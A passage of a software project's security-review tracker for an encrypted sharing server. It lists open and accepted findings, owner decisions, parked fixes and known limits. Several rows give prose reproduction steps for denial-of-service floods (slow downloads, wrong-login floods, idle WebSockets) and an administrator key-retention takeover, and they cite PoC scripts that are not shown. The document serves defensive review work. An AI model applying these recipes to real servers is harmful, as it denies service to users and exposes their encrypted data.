| R6-HTTP-7 | Low | Accepted (small groups: needs many concurrent large reads, a hostile Member or a very large Circle; temporary; the exposure is not larger than before; regression of 996f91e0) | Backend | Accept | Responses with inline content and pages of entries are built whole in memory with no response budget, and the body budget counts its own bodies once while holding them twice | FetchDataManager.readSmallDataObject :199-229 (decrypted byte[], then Base64 in the JSON); FeatureManager.entries with Constants.MAX_ENTRY_PAGE 200 and a 70000-byte kind; SocketHub MAX_PENDING_SENT 32 M characters (:135, :1425); ContentCopier.copyInMemory; BodyReceiver.Pending.arrived :290-298 |
| R6-HTTP-8 | Low | Open | Backend | Fix if cheap | Upload requests do database work before the Session is verified (a transaction of an hour is opened and a query runs) | ShareBean.uploadContent :327-349 (`StreamTransaction.run(... 3600 s)`, then `findCircleIdOfData` before `perform` verifies); ShareBean.processData :386-401 (`circlesOf` before `perform`); UploadDataManager.perform :99-136; the upload is exempt from BodyLimit by path |
| R6-HTTP-10 | Low | Open | Backend | Fix if cheap | `eds.data.max.inline.size` can be set above what the HTTP layer and the heap budget can serve | SettingManager.java :280 (range 1 to 1,048,576,000 for STREAM_MAX_OBJECT_SIZE and DATA_MAX_INLINE_SIZE); BodyCounter.limit :94-98 (Base64 + 1 MiB, about 1.33 GB); BodyReceiver.budget :106-108 (heap/4); application.properties max-body-size 1100M |
| R6-HTTP-11 | Info | Accepted (small groups: observability only; regression of 703ce1c1, 996f91e0) | Backend | Accept | The status and the log are blind to the refusals of the first HTTP layer (413, 408, 503, the redirect and 426), and short-lived under a flood | BodyLimit.refuse, BodyReceiver, SecureTransport.check (Vert.x filters) against StatusFilter (JAX-RS, counts only what reaches it); CommonService.runRequest logs INFO per request (:174); log rotation 10M x 5 (accessories/podman/stone :1333-1336, eds.sh :860-863) |
| R6-HTTP-12 | Info | Open (regression of af5dd6fd) | Backend | Fix if cheap | `RequestSource` says the socket layer sets the source of a frame with `with(String)`, and nothing calls it | eds-core/.../source/RequestSource.java :25-34 (Javadoc), SocketHub (no use); `Crypto.passphraseLimit.take`, `StreamLimit.take` and AuthLimitBean read `RequestSource.current()` |
| R6-HTTP-14 | Info | Accepted (small groups: operations; the deployment (TLS in the stone or at a proxy) is undecided) | Ops | Accept | The TLS certificate is read at the start only, and a vanished WebSocket client stays present for five minutes | application.properties :67-69 (`quarkus.http.ssl.certificate.files`, no `certificate.reload-period`), `quarkus.http.idle-timeout=5M`; SocketEndpoint (no ping / pong) |
| R6-HTTP-15 | Info | Accepted (small groups: the cost is probably small (not measured); the frame is capped at 64 KiB before the AUTH) | Backend | Accept | The first WebSocket frame is parsed in full, with numbers of any length, before the AUTH is looked at | SocketCodec.parse :55-89 (every field, `longValueExact`); SocketHub.handleFirst :671-685; MAX_PENDING_RECEIVED_BEFORE_AUTH 64 KiB (:152) |
| R6-DATA-4 | Low | Open | Backend | Fix if cheap | Two logins of one Member at the session limit, at the same moment, give one "busy" | ProcessMemberManager.loginMember :532-535 (`findSessions`, then `removeSession` of the oldest, no Member lock; other paths use `lockAndRereadMember`); CommonDao.removeSession :756 |
| R6-DATA-7 | Low | Open (regression of d05fd899, b6fbd159) | Backend | Fix if cheap | A stone whose clock differs by more than two minutes from its peers hears nothing from them, with no trace above debug | peers/Peers.java :522-527 (`Math.abs(now - sent) > MAX_AGE_MILLIS` or `sent < connectedAt` returns at debug level before `check` / `lastHeard`), :87; nothing in StatusResponse tells it |
| R6-DATA-8 | Info | Accepted (small groups: negligible: only a RuntimeException in the listener leaves a live connection LISTENing (an SQLException normally means a dead connection, which Agroal drops)) | Backend | Accept | The listening connection goes back to the pool still LISTENing when the loop ends with an exception | peers/PostgresPeers.java :177-203 (`listen`: try-with-resources on `source.open()`, no UNLISTEN; `close()` :165); DatabaseProducer.connectionSource :112-115 (pooled Agroal connections) |
| R6-DATA-9 | Low | Open | Backend | Fix if cheap | A lookup of a Data Object by bare `dataName` takes the newest object of that name over all Circles of the Member | MetadataEntity.java :50-57 (`metadata.findByMemberAndName`, `order by m.id desc`, no Circle or folder condition); DataDao.java :291; FetchDataManager.java :137 |
| R6-DATA-10 | Info | Accepted (small groups: the intended design of 00ae132a, a cost not a defect; the load test numbers decide; regression of 00ae132a) | Backend | Accept | All writes which add stored bytes serialise on the one `eds_versions` row | CommonDao.lockStoredBytes :713, lockForTheFirstAccount (both `select ... from VersionEntity` FOR UPDATE); StorageCeiling.confirm :94 |
| R6-DATA-12 | Info | Accepted (small groups: H2 is the test system; the reviewer says itself it is no problem) | Backend | Accept | The sanity job is exclusive only where a Claims source is installed (PostgreSQL) | SanitizerSchedule.runSanitizing (`Claims.tryClaim(Claims.SANITY, 0)`); PeerStartup.java :80 (Claims installed only for PostgreSQL) |
| R6-DATA-13 | Info | Accepted (small groups: negligible: the first window is under the 5 s grace of the retiring secret, the second is cleared by the peers message and on a gap) | Backend | Accept | Two small windows: a rotation between the Trustee read and the content read of an inline fetch, and a status key in `validKeys` after a withdraw | FetchDataManager.readSmallDataObject :199-232 (content in one statement; RotationBean.GRACE_MILLIS = 5000); StatusBean (`KEY_WITHDRAWN` handler :111; unknown tokens fall through to the Session check) |
| R6-FEAT-3 | Low | Open | Backend | Owner decision | Removing a parent entry removes its children without the child's remove rule, and a closed child dies with its open parent | FeatureManager.java :882-895 (`remove` recurses over `findEntriesAbout` with no `allowed` and no `refuseClosed` per child), :512-534 (`removeEntry` checks the entry and its ancestors), :898-910 (`prune`); FEATURES.md :141 ("an entry about another goes when that one is removed") against :76 ("A closed entry cannot be ... removed") |
| R6-FEAT-5 | Info | Open | Backend | Fix if cheap | The depth cap of 16 leaves orphans and weakens the closed check, and `about_id` has no foreign key | FeatureManager.java :99 (MAX_DEPTH), :774 (`refuseClosed` stops at 16), :883 (`remove` stops at 16); eds-schema.sql :684 (`about_id INTEGER`, no foreign key) |
| R6-FEAT-7 | Low | Open | Backend | Owner decision | Edits, closes and removals of entries are invisible to a client which was offline: no new position, no "changed after" | FeatureManager.java :462-501 (`changeEntry` keeps the position, sets only `changed`), :548-580 (`closeEntry` sets neither), :512-534 (removal); FeatureDao.java :172-232 (only `position` filters, no `changed`, no tombstone); FEATURES.md :137-138 (count / after mean "unread") |
| R6-FEAT-8 | Info | Open | Docs | Fix if cheap | The owner tag lets a database copy group entries by author; FEATURES.md says a copy shows "neither author nor who wrote what" | EntrySeals.java ownerTag (deterministic per Circle Secret and Member); FeatureManager.java :436; EntryEntity.java :70; FEATURES.md :114-117 against SECURITY.md :56, :501 ("who wrote when" is seen by design, hiding it is not a goal); see R6-CRYPTO-9 |
| R6-FEAT-10 | Info | Accepted (small groups: needs a corrupted row (database write access or disk damage); the sanity check already reports it) | Backend | Accept | A damaged entry content is answered as success with `content: null` | FeatureManager.java :1098-1111 (`content()` catches RuntimeException and returns null), :591-598 (the single read the same) |
| R6-FEAT-11 | Info | Accepted (small groups: tests only; they belong to the fixes of R5-FEAT-2, R5-FEAT-3, R5-FEAT-4, R5-FEAT-5 and R5-FEAT-6) | Backend | Accept | Test gaps of the feature code: no test for a concurrent prune, a removed Member, a replaced declaration with entries, a chain deeper than 16, the REST rate, ageing on PostgreSQL | eds-core/src/test/java/net/haugr/eds/core/FeaturesTest.java |
| R6-BBOX-4 | Low | Accepted (small groups: operations; the owner may raise it: for a family stone with no one watching, one flag closes it) | Ops | Accept | No supervision of the container: a crash or an OOM kill leaves the stone down until somebody notices | accessories/podman/stone :1328 (`podman run -d`, no `--restart`, no `--health-on-failure`), :1564-1570 (unit: `Type=oneshot`, `RemainAfterExit=yes`, `Restart=on-failure` only retries the start); Containerfile HEALTHCHECK marks unhealthy, nothing acts on it |
| R6-BBOX-5 | Low | Open. round 6 (read-only review, not run); regression of 9d98cab1 | Ops | Fix if cheap | `masterkey.next` and `masterkey.retired` are not in the .gitignore beside `masterkey` | accessories/podman/.gitignore (lists `logs/`, `eds.env`, `masterkey` only); eds.sh :21-25 put `.next` and `.retired` in the same directory |
| R6-BBOX-6 | Low | Open. round 6 (read-only review, not run); regression of 703ce1c1 | Ops | Fix if cheap | The stone script cannot talk to a stone which serves HTTPS itself, and reports a healthy stone as broken | accessories/podman/stone :160 (`apiUrl` always `http://`), :212 (`edsVersion`, wget), :1744 and :1784 (curl without -L), loadMasterKey, rotateMasterKey, doStatus; TransportPolicy.java :30-36 |
| R6-BBOX-9 | Low | Open (regression of 960f410c) | Docs | Owner decision | The README states the promise as an absolute ("Whoever runs the server sees only ciphertext"); the qualification is only in SECURITY.md | README.md :10-11 (and :28-29, the System Administrator paragraph); SECURITY.md :21, :70, :71, :490, :498; RUNNING.md ("the usual way": proxy, stone and TLS key on one host) |
| R6-BBOX-10 | Low | Accepted (small groups: operations; documentation and templates only; regression of 703ce1c1) | Ops | Accept | The proxy templates add no HSTS header, although RUNNING.md and SECURITY.md say the proxy adds it | accessories/podman/stone helpProxy (nginx: no `add_header`, port 80 does `return 301`; Caddy: no `header Strict-Transport-Security`); SecureTransport (HSTS only when `request.isSSL()`); RUNNING.md :1193; SECURITY.md :403 |
| R6-BBOX-11 | Low | Open | Ops | Owner decision | The storage ceiling does not know the disk: the default of 250 GiB is above a small volume, and PostgreSQL then fails everything | SchemaManager.java :157-173 (250 GiB when `eds.data.max.total.size` is 0); StandardSetting.STREAM_MAX_OBJECT_SIZE (1000 MiB); no per-Member quota; RUNNING.md :299, :330 |
| R6-BBOX-14 | Info | Open (regression of 04298471) | Backend | Fix if cheap | An operator-chosen claim code is only length-checked, and claims are guessed at passphrase speed on an unclaimed stone | ClaimCode.java :63, :159 (MIN_LENGTH 16); MasterKeyManager.java :887-889 (`refused`), :893 |
| R6-BBOX-17 | Info | Accepted (small groups: operations; the name is the stone's own (`STONE_NAME`)) | Ops | Accept | `stone start` removes any stopped container with the container name | accessories/podman/stone :1318 (`podman rm "${name}"`, no label check) |

## Owner decisions waiting

Nothing here is decided; until the owner decides, the safest minimal behaviour stays (`ITERATIONS.md`, section 9). "Now" is the behaviour of aa4c4c1d; "parked" is what `iteration/round-2` would bring.

**Access and accounts**
- Readiness while the stone is locked: report not ready? Now: ready is answered as before (R2-HTTP-7).
- Anonymous `POST /version` (version, database kind, storage ceiling) and the public OpenAPI document. Now: answered to anybody (INPUT-10).
- Who may create accounts: any Circle Administrator invites without a limit (AUTH-7). Now: no limit; parked: 20 pending and 10 an hour per invitation chain. Are the numbers right, and the invitation lifetime of 168 h?
- Claim rule: only a login and the MasterKey request claim a fresh stone. Now: so; test stones keep the open claim?
- The name `admin` is reserved for the Stone Administrator. Now: case-folded only; parked: also its look-alikes (skeleton). Keep the reservation?
- Account names. Now: one rule over Unicode categories; parked: an allow-list (letters, digits, single spaces, `. - _ ' @ · ・`) and a UTS #39 skeleton for uniqueness, which merges i/I/l/1 and O/0 ("ali" and "all" collide). Is `+` allowed? Accept the collisions?
- Passphrase estimator: false refusals near the floors (measured on the parked estimator: 2.8 % of random 15-letter lower-case passphrases, 42 % of random 22-character alphanumerics at the 128-bit MasterKey bar; generated keys pass); dense scripts priced at 10 bits a symbol. Accept?
- The account recovery code is replaced at every passphrase change (now). Ask for a code after login when an account has none?
- PBKDF2 iteration floor (1000 now; recommendation 100000: R5-CRYPTO-4), Sessions of at most a week, renaming the Stone Administrator's account, the German "Stein-Administrator".
- An account an administrator makes keeps its key pair after the Member's first passphrase (R5-AUTHZ-1, proposed Blocks). Now: the operator who chose the first passphrase keeps the keys. Recommendation: a new pair at the first choice (small, no schema change), and block 2.0 on it.
- Entries of a Member who left or was deleted (R5-FEAT-4). Now: nobody can remove their `position`, `track` or `message` entries. Recommendation: Circle Administrators may remove them, and a leaving Member's `position` and `track` are removed.
- The passphrase as PBKDF2 input (CRYPTO-7 / R5-BBOX-3). Now: no normalisation, so a passphrase typed in NFD does not open an account made with NFC. Decide (UTF-8 and NFKC) before the model freeze.

**Limits and defaults**
- Trusted proxies. Now: none (every client behind a proxy is one source, with one share of the passphrase places, one login delay per name and one share of the body places: HTTP4-2). Build a precise mechanism (a socket file only the proxy may open, or a secret header), or keep `local` as the scripts' default?
- `*` in `eds.cors.value`. Now: refused (origins only). Confirm.
- The login delay is refused as busy (503) (now). A brute-force lock per source (parked) gives many sources more guesses, and neighbours behind one NAT lock together.
- Stream pace floor 32 KiB/s and the body limits (now constants: 10 s grace, 32 body places per source, one heap budget; parked: size classes with 64 KiB and 60 s for large bodies). Settings or constants? A JSON body over 64 KiB must arrive within about 70 s (16 MiB inline needs about 2.2 Mbit/s). The default for slow links, and a hint of the setting in the 408 text (R5-HTTP-9): recommendation: the hint now, the number with the limits topic.
- Fair shares of stream places are best effort, many accounts and addresses still win (HTTP4-4); the header read deadline is not possible with the current Vert.x (BLACKBOX4-9; the proxy templates mitigate). Accept both as limits?
- Feature entries: parked limits of 2000 entries a day, 500 events a day, 60 track points an hour per Member. Now: none. Defaults right?
- Download tokens. Now: bound to the live Session. Enough, or a key per token (schema change)?
- MasterKey file sources. Now: an exposed starting file only warns (Kubernetes mounts secrets 0644); parked: refusal of pseudo file systems and oversized files. Refuse also for the starting source? Tolk: an exposed `TOLK_PASSPHRASE_FILE` warns now, parked refuses without an override.
- Delete of a Circle while writes are in flight. Now: answered busy, "try again". Mark the Circle as being deleted instead?
- READ Members can't remove their own entries of a WRITE kind (author rule, now). Allow removal but not change?
- Calendar: parked, the kind decides who an event is about; now Rune reads the "For" list (AUTHZ4-2). Should a call event need `activity`?
- Chamber positions "passed on and not kept" cross the stone as plain JSON (RUNE4-2). Now: so; parked: a notice. Encrypt like call signals?
- CSP `connect-src https:` of Rune (WEB-4) and HSTS includeSubDomains/preload.
- FitNesse: the parked guard needs javac and jar at its start; the replace, symlink, publish, importAndView and instruction responders are removed there. `TOLK_ALLOW_HTTP` naming.
- Tolk and a plain-http stone not on the loopback: passphrase and frames go through the environment's proxy (T2-1). No proxy for plain http, or leave?

**Accepted residues to confirm**
- Rows moved under a non-folder before 96ff101f stay hidden and keep their target undeletable; no repair (TOPIC1-4; 2.0 not live). Revisit if such a database must be kept.
- A Session whose lookup checksum was made with the old MasterKey but whose crypto was sealed with the new one is left to expire (T3-1; written as decided in `PLAN.md` by the topic-3 fix, not by the owner).
- One row which fails its seal holds off the MasterKey take-over until it is repaired (R2-DATA-8; the round-3 reviewers called it as designed).
- A database writer can put an older valid row back (a removed Member's, a lower trust level), delete rows and restore an older database (R5-CRYPTO-1). SECURITY.md lists it as a limit. Recommendation: accept, and write it down fully; a freshness counter would be a schema change before go-live.

**Design work waiting** (from the backlog, each its own topic)
- The body-slot design (HTTP4-1, HTTP4-2): the parked F1 variant is reviewed; proposed instead (2026-12-02): the simpler topic "Simple source-independent limits on slow bodies and downloads" (Summary).
- Chunked removal of a feature with thousands of entries and of a prune after a rule change (R5-FEAT-2), the largest fix of round 5.
- Early detection of a next MasterKey source which differs from the database's (TOPIC6-6) and the owner of `masterkey.next` in `stone check` (NEW-10).
- Values written behind the take-over by request paths (NEW-6, NEW-7).
- The skeleton migration of existing stones (parked: an operator restart with `EDS_RESEAL_ON_START`; automatic?).
- Old rows under a non-folder in the sanity check; `eds_status_keys.label`, `eds_attempts` and `invited_by` unsealed.
- The invitation answer could carry its expiry time (RUNE4-8); a per-room entry quota for Rune; a start warning of `SourceFilter` for wide ranges.
- Operations: Go toolchain advisories (R2-OPS-8), a CI check for unused CVE suppressions, the untested Caddy template, release automation, CodeQL/Semgrep/OSV.
- Rune's administration page lacks the new settings (invitation limits, entries per Member).
- Old test-only suppressions (`findsecbugs:PATH_TRAVERSAL_IN` in ManagementBeanMasterKeyTest) to rework.
- Mixed-version stone pairs (new seals and feature declarations against old stones) before go-live.

## Parked work

`iteration/round-2` (head 905537bb; the streams end at 1b97d719, its own commits since 572d3580: `git log feature/refactor..iteration/round-2`) holds the fixes of round 4 by four streams, each reviewed by a reviewer who did not write it and corrected after the review. Verification of the combined tree (2026-12-02): **red**. FitNesseSuiteIT 1 wrong of 932 (EDS.API), TwoStonesIT fails at "the connection authenticates", SonarQube 39 new violations (new coverage 95.9 %); eds-core 2081 tests and the PostgreSQL tests green. So nothing of it is merged; it is to be taken over topic by topic (cherry-pick per topic, then the topic's own review and verification).

| Stream | Main commits | Review fixes | Round-4 findings it addresses |
|---|---|---|---|
| F1: HTTP bodies, stream places, TLS, contract answers | 78d4315d, 18362feb, afe48f34, b9699f1f (merge 04e89f95) | fa65b8d9 | HTTP4-1 to HTTP4-8, OPS4-2, DATA4-5, BLACKBOX4-1, BLACKBOX4-4, BLACKBOX4-5, BLACKBOX4-9 (proxy part), BLACKBOX4-10, BLACKBOX4-12 |
| F2: names, estimator, skeleton | 14d3e6b6, ed39641d, 2fb76ffa, a482c823, c4a0a635, 22649cb9, ba33ad4a (merge 097fbda5) | e6ea413c, d6e6f09e | AUTHZ4-3 to AUTHZ4-7, AUTHZ4-10, BLACKBOX4-2, BLACKBOX4-6, BLACKBOX4-7, OPS4-6, OPS4-7, RUNE4-5 |
| F3: locks, attempts, seals, calendar, invitation limits | 58710626, 1c3e4c85, 8d034fb8, 42796025, 61d72185, 057bde81, 57d7c494, cf472813 (merge 1b97d719) | 03e009c1, 217864b7 | AUTHZ4-1, AUTHZ4-2, CRYPTO4-1, DATA4-1 to DATA4-4, DATA4-6, BLACKBOX4-3, BLACKBOX4-8, RUNE4-1 (event cap), RUNE4-7 (per-Member cap) |
| F4: Rune, Tolk, operations, documents | 33abc91d, 642dd87c, d0b7ecbd, 1aa1271b, 547a3dba, d9235b94, 770ae229 | 1eb1433e, 6b0dc415, b211b314, 217ce0ee, 88b1093b, 5c81a19e, 988b01bf | AUTHZ4-8, AUTHZ4-9, RUNE4-1, RUNE4-2 (notice only), RUNE4-3, RUNE4-4, RUNE4-6, RUNE4-8, OPS4-1, OPS4-3 (fingerprint), OPS4-4, OPS4-5, OPS4-8 to OPS4-11, CRYPTO4-2, CRYPTO4-3, BLACKBOX4-11 |

DATA4-4, OPS4-1, OPS4-2/HTTP4-3 (in part) and OPS4-3 (in part) were since closed in `feature/refactor` by topics 1, 2, 5 and 6, on their own simpler fixes; their parked commits are superseded. BLACKBOX4-4 (18362feb) and the start messages of BLACKBOX4-12 (afe48f34) were taken from it into `feature/refactor` as `5061745d` and `9d6f051d` (2026-12-03).

The stream reviews found 29 findings in the parked code (F1-1 to F1-5, F2-1 to F2-9, F3-1 to F3-8, F4-1 to F4-7). 28 were fixed by the review-fix commits above, **none of which was reviewed again**; F2-6 is open there (existing rows keep their old `name_lower`, so a name with a mapped look-alike can't log in until the stone is restarted with `EDS_RESEAL_ON_START`; no automatic migration). Ten of them describe a flaw which exists in `feature/refactor` (some in a worse form) and are carried by a row here: F1-1 (HTTP4-1), F2-5 (BLACKBOX4-6, BLACKBOX4-7), F3-1 (AUTH-7), F3-2 (AUTH-2), F4-1 (RUNE4-1), F4-2 (own row), F4-3 (own row; related RUNE4-6), F4-4 (own row), F4-5 (AUTHZ4-8), and the empty passphrase file of F4-7 (AUTHZ4-9). F4-2 to F4-4 were triaged on 2026-12-03 from the F4 review of 770ae229; F4-6 and the rest of F4-7 concern code which exists only on `iteration/round-2` (the proxy check of `stone check`, Tolk's `--passing` notice and the Windows owner check), and F4-1 and F4-5 are the parked fixes' own gaps in rows which already exist. The others came with the streams' own code. d6e6f09e reports one failure of PostgresPeersListenTest which passed when run alone (a flaky test, not analysed).

## Known limits

Documented limits, not defects; each is written in the document named, and the row named carries what is still open about it.

- **Many sources share out the places.** The passphrase places, the login delay and the pre-AUTH sockets are shared by source: a botnet or an IPv6 range of many /64 still takes every place, and everybody behind one NAT or behind an untrusted proxy is one source. `SECURITY.md`, "The cost of a passphrase, and unknown names" (AVAIL-2, AVAIL-3).
- **Fair shares of the stream places are best effort.** Shares by source first, then by Member; many sources each holding a place keep everyone else out. `SECURITY.md`, "Places of the streams". `RUNNING.md` (stream limits) says only that a few Members can't keep anybody out and doesn't name the limit (HTTP4-4).
- **No header read deadline.** The HTTP layer of Vert.x has none, and there is no limit of the connections open at once; a client which trickles its headers keeps a connection until the idle timeout. `SECURITY.md`, "Safe defaults of the server", "Slow and idle connections"; the proxy in front absorbs it (BLACKBOX4-9, AVAIL-4).
- **DNS rebinding of a MasterKey source.** The name checked for a public address is resolved again at the connection. `SECURITY.md`, "The MasterKey source". Re-found in round 6 (R6-CRYPTO-7): the reviewer wants the connection to use the address which was checked.
- **Look-alike letters of different scripts** and compatibility forms are different names. `SECURITY.md`, "Names, invitations and Circle Administrators" (AUTHZ4-7, BLACKBOX4-6, BLACKBOX4-7).
- **The clipboard.** Rune empties a copied recovery code when the dialog closes and after a minute, but a clipboard history or manager may keep it, and a page without the focus can't write the clipboard (the browser refuses), so a tab in the background is emptied only when it gets the focus again. `RUNE.md`, the account recovery code; the focus case is written only in `secret-clipboard.ts` (RUNE3-5, AUTHZ4-8).
- **Peers channel.** The CPU of reading the notifications of a flood is the database's and the stone's. `SECURITY.md`, "Several stones on one database".
- **Claims held by a database session** stop the rotations and the sanity job until the owner ends that session; the stone only counts and tells. `SECURITY.md`, "Several stones on one database" (PEER-2).
- **An old MasterKey source kept as the main one** after a replacement, on a database whose holder marked the new version as next again, is used. `SECURITY.md`, "Replacing the MasterKey"; `RUNNING.md` says to remove the old source.
- **Rows put back, rows deleted, an older database restored.** A database writer can replay an older valid row with its seal, delete rows and restore an older database; the seals bind a row to its id, not to its age. `SECURITY.md`, "What a database writer can still do" (R5-CRYPTO-1, which holds the owner question of a freshness counter).
- **The Tolk agent** serves any process of the same user, as `ssh-agent` does. `TOLK.md` (CLI-6).
- **What the database shows without the MasterKey** (names of chambers aside, sizes). `SECURITY.md`, "What the stone still sees" (CRYPTO-8).
- **Display names are not unique** (owner decision: not unique, never empty, plain text). `SECURITY.md`, "Names, invitations and Circle Administrators": every client shows the account name beside the display name (INPUT-8).

## Details

Only the rows which are not Fixed, the `Blocks` rows first. Each says how to reproduce it, what closes it, whether it waits for the owner, its scope and its relevance for 2.0.

### RUNE4-2: In a chamber, the "passed on and not kept" positions cross the stone as plain JSON, and Rune doesn't say so

- Severity: Medium; CONFIRMED
- Status: Open (parked fix). round-4 change only on iteration/round-2 (d0b7ecbd: notice only, no encryption)
- Scope: Rune
- Relevance: Blocks: in a chamber the positions cross the stone in clear: the server admin (or the TLS proxy) reads plaintext the chamber promises to hide; seal them as call signals are, or don't relay them in a chamber; also an owner question
- Where: webui/src/features/reporter.ts:76-82; components/location-pane.ts:84-94, 167
- Reproduction: A chamber Member chooses passing positions; a second socket records the stone relaying SIGNAL location {"lat":..,"lon":..} in plain text.
- To close it: Seal the signal in a chamber as calls do; until then hide the passing choice or show the notice
- Owner decision: encrypt chamber positions like call signals? (the owner backlog)
- Fix reviewed on iteration/round-2: d0b7ecbd, 88b1093b (notice only; F4-7 Tolk notice order fixed by 88b1093b)

### R5-AUTHZ-1 / R6-AUTHZ-1: An account an administrator makes keeps its key pair when the Member chooses their own passphrase: the administrator who knew the first passphrase keeps the keys

- Severity: Medium; CONFIRMED; long-standing
- Status: Open. round 5 (bddf7ff6), authz reviewer. SECURITY.md ("A change of the passphrase keeps the keys") argues the keys may stay because a new pair would only protect against an old copy of the private key, whose holder already has the Circle Secrets of that time; that holds for the Circles of the time, not for the Circles an administrator-made account joins later
- Scope: Backend
- Relevance: Blocks: breaks the promise on the common path (Rune "New user", Tolk, `createMember`): the operator, who holds the MasterKey and chose the first passphrase, opens the private key from a copy of the database made before the Member's first choice and unwraps every Circle Secret wrapped to that public key later, for good; only `rotateKeys` ends it and nothing tells the Member to run it; the invitation path is clean (keys are made at the acceptance); the fix is small and needs no schema change (proposal of 2026-12-03; the owner may overrule)
- Where: ProcessMemberManager.java:updateMember (firstChoice path) -> updateOwnCredential -> AbstractManager.changePassphrase (keeps `keyPair`, :859); createMember -> AbstractManager.newAccount (:737); ProcessCircleManager.createCircle with `memberId` of a Member who has not chosen yet; SECURITY.md "A change of the passphrase keeps the keys"
- Reproduction: PoC authz/t17.py (under .claude/scratch/review/round5/): root creates `gus` with P0 and a Circle for gus (`memberId`); gus changes to P1 and logs in; fetchCircles shows the Circle and its key decrypts: the Circle Secret wrapped to the old public key still opens, so the key pair is the one made under P0.
- To close it: At the first choice of an account with `mustChangePassphrase` (and at a recovery of such an account) make a new pair with the code of `rekeyMember` (`rekeyAndSetPassphrase` plus `rewrapCircleSecrets` for its Trustee rows) instead of `changePassphrase`; the recovery code that first choice issues anyway then seals the new pair. Else document it and let Rune and Tolk run `rotateKeys` after the first choice.
- Owner decision: Block 2.0 on it? Recommendation: yes (cheap, no schema change); SECURITY.md then says the first choice of an administrator-made account makes a new pair.
- Re-found in round 6 (R6-AUTHZ-1): same flaw, from the other side, and a variant the row lacks. Variant (a), the active take-over: administrator A creates `bob` with P, a Circle Administrator adds `bob` with `addTrustee` (or invites the existing name; only a pending invitation is refused, `ProcessTrusteeManager.addTrustee :110` calls `refusePendingInvitation` only; login is allowed while `mustChangePassphrase`), A logs in as `bob` with P, makes the first choice P2 (the one request allowed), logs in with P2 and fetches the Circle's data, and `bob` can no longer log in with P. The proposed fix of this row (a new key pair at the first choice) does NOT close variant (a): the administrator makes the first choice himself and the new pair is his, so he re-wraps the Circles himself. The reviewer's fix does: refuse a Trustee (`addTrustee`, the invite of an existing name, the owner of a new Circle) for an account with `mustChangePassphrase`, the way a pending invitation is refused (ILLEGAL_ACTION). The new pair at the first choice closes variant (b), the one of this row, and the refusal closes (a): both are needed. Reviewer: Medium, likelihood medium (the usual set-up is: the administrator creates the accounts, then the rooms are filled; the window lasts until each person first logs in). Not run: a test as described would confirm it

### AVAIL-1: Any Member can starve the whole stone with slow-reading downloads (DB pool and workers held by streaming)

- Severity: High; CONFIRMED
- Status: Partly (95e790fe, 974b6000, 3e24b752, 996f91e0); rest: HTTP4-4. round-2 re-attack broken (R2-HTTP-1 uploads, R2-HTTP-2 slow readers); round-3 HTTP3-1/HTTP3-2 fixed by 996f91e0/3e24b752; round-4 re-attack partly: spreading places over sources keeps everyone out, HTTP4-4 (and BLACKBOX4-1)
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of service by a Member, no data loss; rest (HTTP4-4) closes with the topic 'Simple source-independent limits on slow bodies and downloads'
- Where: GET /api/v1/data/{id}/content: eds-core/.../services/DataService.java, stream/ContentStreamer, StreamLimit
- Reproduction: Log in, open ~60 connections with GET /api/v1/data/<id>/content and read nothing; login and fetchCircles then answer 594 "Unable to acquire JDBC Connection".
- To close it: Share stream places by Member across the stone (not by source first) so many addresses cannot hold every place
- Owner decision: fair shares of stream places are best effort (many accounts and addresses still win): accept?
- Fix reviewed on iteration/round-2: 78d4315d, fa65b8d9 (F1 review: F1-1..F1-5 found, then fixed in fa65b8d9; combined tree RED)

### AVAIL-2 / R5-HTTP-1: Anonymous flood of wrong-passphrase logins exhausts the PBKDF2 places: legitimate logins fail with 503 (SERVICE_BUSY)

- Severity: Medium; CONFIRMED
- Status: Partly (29a3af17, ef28b7c4); rest: AUTHZ4-4; one source behind an untrusted proxy (owner decision). code: PassphraseLimit shares places by RequestSource; but behind a proxy all clients are one source (R2-OPS-1; HTTP3-3 for `local`; ef28b7c4 now trusts no proxy by default), and a Unicode-space name variant holds a place while it waits for the delay (AUTHZ4-4); many sources stay a documented botnet case
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of service by an outside flood, no data loss; the topic 'Simple source-independent limits on slow bodies and downloads' bounds the places held, AUTHZ4-4 is its own cheap fix; the trusted-proxy default stays an owner decision
- Where: eds-core/.../jce/PassphraseLimit.java, AbstractManager.verifyRequest/unknownAccount, POST /members/login
- Reproduction: 40-150 threads loop POST /members/login with an unknown name and a wrong passphrase; the real administrator's logins get 503 SERVICE_BUSY about half the time.
- To close it: A precise trusted-proxy mechanism (Unix socket or secret header) so proxied clients are separate sources; admit the canonical name before taking a place (AUTHZ4-4); require a proxy rate limit in the docs
- Owner decision: trusted-proxy default (none now: every client behind a proxy is one source) and per-source limits
- Re-found in round 5 (R5-HTTP-1; reviewer: caused by ef28b7c4, a new stone trusts no proxy, together with 55baa707, the delay by name and source; a miss of those, already named in this row as the trade-off of ef28b7c4): PoC http/: 6 parallel loops of wrong logins for `admin`, then the owner's correct login from the same source three times, 3 s apart: 503 each time (the delay takes the next free time of the name and source before the passphrase is checked, so the right passphrase is refused too). The same shared-source effect holds for the pre-AUTH sockets (8 per source: PoC http/ws2.mjs), the 32 body places (HTTP4-2) and the stream places (HTTP4-4). The reviewer's cheap steps: warn on every untrusted `X-Forwarded-For` (rate limited) and show it in readiness/status as a configuration problem, say in RUNNING.md that behind a proxy the default makes the guards global, and consider letting a correct passphrase skip the queue behind guesses. The deployment is undecided (see Owner decisions waiting).

### AVAIL-3: Pre-authentication WebSocket slots (256 global) can be held by anonymous clients, refusing real users

- Severity: Medium; CONFIRMED
- Status: Partly (29a3af17, 5c45a011); rest: R2-HTTP-6. code: 8 waiting sockets per source, 5 s AUTH deadline; round-2 R2-HTTP-6 (many sources holding one each) fixed 5c45a011, round-3 re-attack partly held: ~10,000 connects/s from 256 sources still evict some real AUTHs (no new id)
- Scope: Backend
- Relevance: Fix if cheap: temporary denial of the live channel by an outside flood, no data loss; with the topic 'Simple source-independent limits on slow bodies and downloads': one stone-wide cap of pre-AUTH sockets with the 5 s AUTH deadline, no per-source share
- Where: eds-core/.../socket/SocketHub.java (MAX_WAITING_FOR_AUTH, PreAuthSlots), SocketEndpoint.java
- Reproduction: Open 300 WebSockets to /api/v1/socket and send nothing (re-open when dropped); a real client's AUTH is closed 1013 "Too many connections wait for AUTH".
- To close it: Authenticate during the upgrade (short-lived ticket in the URL or subprotocol) so unauthenticated sockets never take a place

### AVAIL-4 / R6-HTTP-9: No read/idle timeout and no connection cap: slow-request (slowloris) connections stay open indefinitely

- Severity: Low; CONFIRMED
